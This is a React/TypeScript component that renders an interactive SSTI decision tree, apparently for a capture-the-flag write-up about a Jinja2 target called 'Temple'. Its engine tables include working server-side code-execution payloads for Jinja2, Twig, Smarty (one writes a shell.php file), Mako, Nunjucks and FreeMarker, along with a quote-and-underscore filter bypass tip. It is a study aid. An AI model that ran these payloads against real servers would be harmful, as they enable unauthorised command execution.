import { Fragment, useState } from "react";
import { Choices, Command, Widget } from "./Widget";

/* ── Types & Interfaces ───────────────────────────────────────────────────── */

export type EngineId =
  "jinja2" | "twig" | "smarty" | "mako" | "unknown-curly" | "unknown-dollar" | "not-vulnerable";

export interface SstiEngineInfo {
  id: EngineId;
  name: string;
  language: string;
  frameworks: string[];
  description: string;
  probeBehavior: string;
  rceSnippet: string;
  templeNote?: string;
}

export interface DecisionNode {
  id: string;
  label: string;
  code: string;
  type: "probe" | "leaf";
  engineId?: EngineId;
  description: string;
  expectedTrue?: string;
  expectedFalse?: string;
  successTarget?: string;
  failTarget?: string;
  x: number; // Percentage 0-100 on canvas
  y: number; // Percentage 0-100 on canvas
}

export interface TreeEdge {
  id: string;
  from: string;
  to: string;
  isSuccess: boolean;
  label: string;
  badge: string;
}

/* ── Engine Knowledge Base ────────────────────────────────────────────────── */

const ENGINE_DETAILS: Record<EngineId, SstiEngineInfo> = {
  jinja2: {
    id: "jinja2",
    name: "Jinja2 / Python",
    language: "Python",
    frameworks: ["Flask", "Django (Jinja)", "FastAPI", "Ansible"],
    description:
      "Python's premier templating engine. Expressions inside {{ ... }} execute with standard Python language semantics. String multiplication replicates strings ('7'*7 produces '7777777'). RCE is achieved by traversing Python's object hierarchy to access os or subprocess modules.",
    probeBehavior:
      "{{7*'7'}} evaluates to '7777777' because Python natively implements string replication via the * operator.",
    rceSnippet:
      "{{cycler|attr('__init__')|attr('__globals__')|attr('__getitem__')('os')|attr('popen')('id')|attr('read')()}}",
    templeNote:
      "Temple filters quotes (') and underscores (_). Bypass this by using hex escapes (\\x5f) with |attr() or extracting strings from request.args.",
  },
  twig: {
    id: "twig",
    name: "Twig / PHP",
    language: "PHP",
    frameworks: ["Symfony", "Drupal", "Craft CMS", "Grav"],
    description:
      "PHP's modern templating engine. In PHP, strings multiplied by numbers undergo automatic loose type coercion: string '7' is coerced to integer 7, resulting in 49 rather than '7777777'.",
    probeBehavior:
      "{{7*'7'}} evaluates to 49 because PHP automatically coerces the string '7' to numeric 7 before computing 7 * 7.",
    rceSnippet:
      "{{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}",
  },
  smarty: {
    id: "smarty",
    name: "Smarty / PHP",
    language: "PHP",
    frameworks: ["PrestaShop", "X-Cart", "Legacy CMS"],
    description:
      "A veteran PHP template engine. Smarty uses single curly braces { ... } or ${ ... } with distinct comment syntax {* ... *}. If comment tags are stripped silently by the template parser, Smarty is confirmed.",
    probeBehavior:
      "a{*comment*}b returns 'ab' because Smarty strips out {*comment*} as a native template comment block.",
    rceSnippet:
      "{system('id')} or {Smarty_Internal_Write_File::writeFile('shell.php','<?php phpinfo(); ?>',true)}",
  },
  mako: {
    id: "mako",
    name: "Mako / Python",
    language: "Python",
    frameworks: ["Pyramid", "Pylons", "Turbogears"],
    description:
      "A fast Python templating engine compiling templates directly to pure Python bytecode. Supports inline Python expressions natively within ${ ... } syntax.",
    probeBehavior:
      "${'z'.join('ab')} evaluates to 'azb' because Mako directly executes standard Python string methods inside ${...}.",
    rceSnippet: "${__import__('os').popen('id').read()}",
  },
  "unknown-curly": {
    id: "unknown-curly",
    name: "Unknown {{...}} Engine",
    language: "JavaScript / Java",
    frameworks: ["Nunjucks (Node.js)", "Pebble (Java)", "Tornado (Python)", "Liquid"],
    description:
      "The application evaluated {{7*7}} to 49, but the {{7*'7'}} test did not match Jinja2 or Twig. Test engine-specific built-ins like constructor access in Nunjucks or Java reflection in Pebble.",
    probeBehavior:
      "Evaluated {{7*7}} to 49, but failed both Python string multiplication and PHP loose type coercion branches.",
    rceSnippet:
      '{{range.constructor(\'return global.process.mainModule.require("child_process").execSync("id")\')()}}',
  },
  "unknown-dollar": {
    id: "unknown-dollar",
    name: "Unknown ${...} Engine",
    language: "Java",
    frameworks: ["FreeMarker (Java)", "Velocity (Java)", "Pebble", "Groovy"],
    description:
      "The application evaluates ${7*7} to 49, but does not execute Mako Python methods or Smarty comments. This indicates a Java-based template engine like Apache FreeMarker or Velocity.",
    probeBehavior:
      "Evaluated ${7*7} to 49, but failed Smarty comment syntax and Mako join string evaluation.",
    rceSnippet: '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}',
  },
  "not-vulnerable": {
    id: "not-vulnerable",
    name: "Not Vulnerable / Literal String",
    language: "N/A",
    frameworks: ["Static HTML", "Safe Context Binding", "Escaped Output"],
    description:
      "Neither ${7*7} nor {{7*7}} were calculated by the server. Input was either HTML entity encoded, echoed literally without passing to an engine, or passed safely through context arguments.",
    probeBehavior:
      "Inputs ${7*7} and {{7*7}} were printed literally without mathematical evaluation.",
    rceSnippet:
      "No SSTI exploit available. Test for XSS, SQLi, or Client-Side Template Injection (CSTI).",
  },
};

/* ── Tree Graph Coordinates (Spaced 0-100% on 1000x620 ViewBox) ──────────── */

const CANVAS_WIDTH = 1000;
const CANVAS_HEIGHT = 620;

const NODES: DecisionNode[] = [
  // Level 0: Root Probe
  {
    id: "root",
    label: "Root Expression Probe",
    code: "${7*7}",
    type: "probe",
    description:
      "Inject ${7*7} to verify if the template engine processes dollar-bracket expressions.",
    expectedTrue: "Evaluated (49)",
    expectedFalse: "Literal / Unhandled",
    successTarget: "smarty-comment",
    failTarget: "probe-curly",
    x: 8,
    y: 50,
  },

  // Level 1 (Top Branch: Dollar evaluation match)
  {
    id: "smarty-comment",
    label: "Smarty Comment Test",
    code: "a{*comment*}b",
    type: "probe",
    description: "Inject a{*comment*}b to test if server strips native Smarty template comments.",
    expectedTrue: "Returns 'ab' (Comment Stripped)",
    expectedFalse: "Literal / Error",
    successTarget: "leaf-smarty",
    failTarget: "probe-mako",
    x: 32,
    y: 24,
  },

  // Level 1 (Bottom Branch: Double curly fallback)
  {
    id: "probe-curly",
    label: "Double Curly Test",
    code: "{{7*7}}",
    type: "probe",
    description:
      "Inject {{7*7}} to test if server evaluates Jinja2, Twig, or Nunjucks expressions.",
    expectedTrue: "Evaluated (49)",
    expectedFalse: "Literal (Not Vulnerable)",
    successTarget: "probe-multiply",
    failTarget: "leaf-not-vulnerable",
    x: 32,
    y: 76,
  },

  // Level 2 (Top-Top: Smarty confirmed leaf)
  {
    id: "leaf-smarty",
    label: "Smarty Confirmed",
    code: "Smarty (PHP)",
    type: "leaf",
    engineId: "smarty",
    description: "Identified Smarty template engine (PHP stack).",
    x: 58,
    y: 12,
  },

  // Level 2 (Top-Mid: Probe Mako)
  {
    id: "probe-mako",
    label: "Python Method Test",
    code: '${"z".join("ab")}',
    type: "probe",
    description: 'Inject ${"z".join("ab")} to test for native Python string method execution.',
    expectedTrue: "Returns 'azb'",
    expectedFalse: "Literal / Error",
    successTarget: "leaf-mako",
    failTarget: "leaf-unknown-dollar",
    x: 58,
    y: 35,
  },

  // Level 2 (Bottom-Top: Probe Multiply Jinja vs Twig)
  {
    id: "probe-multiply",
    label: "Type Multiplication Test",
    code: "{{7*'7'}}",
    type: "probe",
    description:
      "Differentiate between Python string repetition ('7777777') and PHP loose numeric coercion (49).",
    expectedTrue: "Returns '7777777' (Jinja2)",
    expectedFalse: "Returns 49 (Twig)",
    successTarget: "leaf-jinja2",
    failTarget: "leaf-twig",
    x: 58,
    y: 65,
  },

  // Level 2 (Bottom-Bottom: Leaf Not Vulnerable)
  {
    id: "leaf-not-vulnerable",
    label: "No SSTI Detected",
    code: "Not Vulnerable",
    type: "leaf",
    engineId: "not-vulnerable",
    description: "Template expressions are printed literally or securely escaped.",
    x: 58,
    y: 89,
  },

  // Level 3 (Final Leaves - Spacious vertical spacing)
  {
    id: "leaf-mako",
    label: "Mako Confirmed",
    code: "Mako (Python)",
    type: "leaf",
    engineId: "mako",
    description: "Identified Mako template engine (Python stack).",
    x: 87,
    y: 22,
  },
  {
    id: "leaf-unknown-dollar",
    label: "Java / Other ${...}",
    code: "FreeMarker / Velocity",
    type: "leaf",
    engineId: "unknown-dollar",
    description: "Likely Java FreeMarker or Velocity template engine.",
    x: 87,
    y: 38,
  },
  {
    id: "leaf-jinja2",
    label: "Jinja2 Confirmed",
    code: "Jinja2 (Python)",
    type: "leaf",
    engineId: "jinja2",
    description: "Identified Jinja2 template engine (Flask / Python). This matches Temple!",
    x: 87,
    y: 54,
  },
  {
    id: "leaf-twig",
    label: "Twig Confirmed",
    code: "Twig (PHP)",
    type: "leaf",
    engineId: "twig",
    description: "Identified Twig template engine (PHP / Symfony).",
    x: 87,
    y: 70,
  },
  {
    id: "leaf-unknown-curly",
    label: "Nunjucks / Pebble {{...}}",
    code: "Unknown {{...}}",
    type: "leaf",
    engineId: "unknown-curly",
    description: "Likely Node.js Nunjucks or Java Pebble template engine.",
    x: 87,
    y: 86,
  },
];

/* ── Connection Edges with Decision Badges ────────────────────────────────── */

const EDGES: TreeEdge[] = [
  // From Root
  {
    id: "e1",
    from: "root",
    to: "smarty-comment",
    isSuccess: true,
    label: "Evaluated (49)",
    badge: "✓ 49",
  },
  {
    id: "e2",
    from: "root",
    to: "probe-curly",
    isSuccess: false,
    label: "Literal / Unhandled",
    badge: "✗ Literal",
  },

  // From smarty-comment
  {
    id: "e3",
    from: "smarty-comment",
    to: "leaf-smarty",
    isSuccess: true,
    label: "Yields 'ab'",
    badge: "✓ 'ab'",
  },
  {
    id: "e4",
    from: "smarty-comment",
    to: "probe-mako",
    isSuccess: false,
    label: "Literal",
    badge: "✗ Literal",
  },

  // From probe-mako
  {
    id: "e5",
    from: "probe-mako",
    to: "leaf-mako",
    isSuccess: true,
    label: "Yields 'azb'",
    badge: "✓ 'azb'",
  },
  {
    id: "e6",
    from: "probe-mako",
    to: "leaf-unknown-dollar",
    isSuccess: false,
    label: "Literal / Error",
    badge: "✗ Error",
  },

  // From probe-curly
  {
    id: "e7",
    from: "probe-curly",
    to: "probe-multiply",
    isSuccess: true,
    label: "Evaluated (49)",
    badge: "✓ 49",
  },
  {
    id: "e8",
    from: "probe-curly",
    to: "leaf-not-vulnerable",
    isSuccess: false,
    label: "Literal / Error",
    badge: "✗ Literal",
  },

  // From probe-multiply
  {
    id: "e9",
    from: "probe-multiply",
    to: "leaf-jinja2",
    isSuccess: true,
    label: "Yields '7777777'",
    badge: "✓ '7777777'",
  },
  {
    id: "e10",
    from: "probe-multiply",
    to: "leaf-twig",
    isSuccess: false,
    label: "Yields 49 (Cast)",
    badge: "✗ 49",
  },
  {
    id: "e11",
    from: "probe-multiply",
    to: "leaf-unknown-curly",
    isSuccess: false,
    label: "Error / Other",
    badge: "✗ Other",
  },
];

/* ── Path Presets ─────────────────────────────────────────────────────────── */

const PRESETS: Record<
  string,
  { label: string; badge?: string; path: string[]; targetEngine: EngineId }
> = {
  temple: {
    label: "This machine (Jinja2)",
    badge: "TARGET",
    path: ["root", "probe-curly", "probe-multiply", "leaf-jinja2"],
    targetEngine: "jinja2",
  },
  twig: {
    label: "PHP Symfony (Twig)",
    path: ["root", "probe-curly", "probe-multiply", "leaf-twig"],
    targetEngine: "twig",
  },
  smarty: {
    label: "PHP PrestaShop (Smarty)",
    path: ["root", "smarty-comment", "leaf-smarty"],
    targetEngine: "smarty",
  },
  mako: {
    label: "Python Pyramid (Mako)",
    path: ["root", "smarty-comment", "probe-mako", "leaf-mako"],
    targetEngine: "mako",
  },
  freemarker: {
    label: "Java FreeMarker (${...})",
    path: ["root", "smarty-comment", "probe-mako", "leaf-unknown-dollar"],
    targetEngine: "unknown-dollar",
  },
  nunjucks: {
    label: "Node.js Nunjucks ({{...}})",
    path: ["root", "probe-curly", "probe-multiply", "leaf-unknown-curly"],
    targetEngine: "unknown-curly",
  },
  safe: {
    label: "Not Vulnerable",
    path: ["root", "probe-curly", "leaf-not-vulnerable"],
    targetEngine: "not-vulnerable",
  },
};

const VIEWS = [
  ["map", "Map"],
  ["steps", "Step by step"],
  ["compare", "Compare engines"],
] as const;
const EXAMPLES = Object.entries(PRESETS).map(([key, p]) => [key, p.label] as const);

const WIDTH = 660;
const HEIGHT = 560;
const BOX = { width: 142, height: 76 };
/** The tests stand in four columns. */
const COLUMN_GAP = (WIDTH - BOX.width - 2) / 3;
const nodeById = (id: string) => NODES.find((n) => n.id === id)!;
const place = ({ x, y }: DecisionNode) => ({
  x: Math.round(x / 29) * COLUMN_GAP + BOX.width / 2 + 1,
  y: (y / 100) * HEIGHT,
});

/** The way from the first test to this one. */
function pathTo(id: string): string[] {
  const edge = EDGES.find((e) => e.to === id);
  return edge ? [...pathTo(edge.from), id] : [id];
}

/** Which template engine is it? A few tests lead to the answer. */
export function SstiDecisionTree({ defaultPreset = "temple" }: { defaultPreset?: string }) {
  const [view, setView] = useState<(typeof VIEWS)[number][0]>("map");
  const [path, setPath] = useState((PRESETS[defaultPreset] ?? PRESETS.temple).path);
  const last = nodeById(path[path.length - 1]);
  const engine = last.engineId && ENGINE_DETAILS[last.engineId];
  const example = EXAMPLES.find(([key]) => PRESETS[key].path.join() === path.join())?.[0] ?? null;

  return (
    <Widget
      title="Which template engine is it?"
      note="Send a test, look at the answer and follow the line. The tests come from the PortSwigger decision tree."
    >
      <div className="space-y-4">
        <Choices label="View" options={VIEWS} value={view} onChange={setView} />
        {view === "map" && (
          <label className="flex flex-wrap items-center gap-x-4 gap-y-2">
            <span className="font-semibold">Show the path for</span>
            <select
              className="field w-auto font-sans!"
              value={example ?? ""}
              onChange={(e) => setPath(PRESETS[e.target.value].path)}
            >
              {!example && <option value="">Your own choice</option>}
              {EXAMPLES.map(([key, label]) => (
                <option key={key} value={key}>
                  {label}
                </option>
              ))}
            </select>
          </label>
        )}
      </div>

      <div className="mt-5">
        {view === "map" && <Map path={path} onChoose={(id) => setPath(pathTo(id))} />}
        {view === "steps" && <Steps path={path} onChange={setPath} />}
        {view === "compare" && <Compare />}
      </div>

      {view !== "compare" && engine && (
        <div className="mt-6" aria-live="polite">
          <p className="font-display text-xl">{engine.name}</p>
          <p className="mt-2 leading-normal">{engine.probeBehavior}</p>
          <p className="mt-2 leading-normal">{engine.description}</p>
          <p className="mt-2 leading-normal">
            <span className="text-soft">Used by: </span>
            <span className="font-semibold">{engine.frameworks.join(", ")}</span>
          </p>
          <Command code={engine.rceSnippet} what="the payload" />
          {engine.templeNote && <p className="mt-4 leading-normal">{engine.templeNote}</p>}
        </div>
      )}
    </Widget>
  );
}

function Map({ path, onChoose }: { path: string[]; onChoose: (id: string) => void }) {
  const onPath = (edge: TreeEdge) => path.includes(edge.from) && path.includes(edge.to);
  // The chosen lines are drawn last, on top of the others.
  const edges = [...EDGES].sort((a, b) => Number(onPath(a)) - Number(onPath(b)));

  return (
    <div tabIndex={0} role="group" aria-label="Map of the tests" className="overflow-x-auto">
      <svg viewBox={`0 0 ${WIDTH} ${HEIGHT}`} className="block w-full min-w-[640px]">
        {edges.map((edge) => {
          const from = place(nodeById(edge.from));
          const to = place(nodeById(edge.to));
          const start = from.x + BOX.width / 2;
          const end = to.x - BOX.width / 2;
          const middle = (start + end) / 2;
          return (
            <path
              key={edge.id}
              d={`M${start} ${from.y}C${middle} ${from.y} ${middle} ${to.y} ${end} ${to.y}`}
              fill="none"
              className={onPath(edge) ? "stroke-link" : "stroke-foreground/35"}
              strokeWidth={onPath(edge) ? 3.5 : 1.25}
            />
          );
        })}
        {NODES.map((node) => {
          const { x, y } = place(node);
          const chosen = path.includes(node.id);
          const answer = EDGES.find((e) => e.to === node.id)?.label;
          return (
            <foreignObject
              key={node.id}
              x={x - BOX.width / 2}
              y={y - BOX.height / 2}
              width={BOX.width}
              height={BOX.height}
            >
              <button
                type="button"
                aria-pressed={chosen}
                onClick={() => onChoose(node.id)}
                className="flex h-full w-full flex-col justify-center border border-foreground/50 bg-background px-2 text-left leading-tight hover:border-foreground aria-pressed:border-foreground aria-pressed:bg-foreground aria-pressed:text-background"
              >
                <span className="text-[12.5px]">{answer ?? "Start here"}</span>
                <span
                  className={`mt-1 text-[13px] font-semibold ${node.type === "probe" ? "font-mono" : ""}`}
                >
                  {node.code}
                </span>
              </button>
            </foreignObject>
          );
        })}
      </svg>
    </div>
  );
}

function Steps({ path, onChange }: { path: string[]; onChange: (path: string[]) => void }) {
  const probes = path.map(nodeById).filter((n) => n.type === "probe");
  return (
    <ol className="border-t border-line">
      {probes.map((probe, i) => (
        <li
          key={probe.id}
          className="grid grid-cols-[2.25rem_minmax(0,1fr)] border-b border-line py-4 leading-normal"
        >
          <span className="font-display text-xl leading-snug">{i + 1}</span>
          <div>
            <p>
              Send <code className="bg-chip px-1.5 py-0.5 text-[0.875em]">{probe.code}</code>
            </p>
            <p className="mt-1.5 text-soft">{probe.description}</p>
            <div className="mt-3">
              <Choices
                label="What came back?"
                options={EDGES.filter((e) => e.from === probe.id).map((e) => [e.to, e.label])}
                value={path[path.indexOf(probe.id) + 1] ?? null}
                onChange={(id) => onChange(pathTo(id))}
              />
            </div>
          </div>
        </li>
      ))}
    </ol>
  );
}

const ENGINES = [
  ["Jinja2", "Python", "{{7*'7'}}", "7777777", "Flask, Django, FastAPI"],
  ["Twig", "PHP", "{{7*'7'}}", "49", "Symfony, Craft CMS"],
  ["Smarty", "PHP", "a{*comment*}b", "ab", "PrestaShop, older PHP sites"],
  ["Mako", "Python", "${'z'.join('ab')}", "azb", "Pyramid, Pylons"],
  ["FreeMarker", "Java", "${7*7}", "49", "Spring, Liferay, Java EE"],
];
const PAYLOADS = [
  "cycler.__init__.__globals__['os'].popen()",
  "_self.env.registerUndefinedFilterCallback()",
  "{system('id')}",
  "${__import__('os').popen('id').read()}",
  '<#assign ex="freemarker.template.utility.Execute"?new()>',
];

function Compare() {
  return (
    <div className="overflow-x-auto">
      <table className="w-full min-w-[38rem] text-left text-[0.9375rem]">
        <thead className="text-soft">
          <tr className="border-b border-line">
            {["Engine", "Language", "Test", "Answer", "Used by"].map((head) => (
              <th key={head} className="py-2 pr-5 font-semibold">
                {head}
              </th>
            ))}
          </tr>
        </thead>
        <tbody>
          {ENGINES.map(([name, language, test, answer, users], i) => (
            <Fragment key={name}>
              <tr className="align-top leading-snug">
                <th className="pr-5 pt-3 font-semibold">{name}</th>
                <td className="pr-5 pt-3">{language}</td>
                <td className="pr-5 pt-3 font-mono text-sm">{test}</td>
                <td className="pr-5 pt-3 font-mono text-sm font-semibold">{answer}</td>
                <td className="pt-3">{users}</td>
              </tr>
              <tr className="border-b border-line">
                <td />
                <td colSpan={4} className="pb-3 pt-1.5 font-mono text-sm text-soft">
                  {PAYLOADS[i]}
                </td>
              </tr>
            </Fragment>
          ))}
        </tbody>
      </table>
    </div>
  );
}
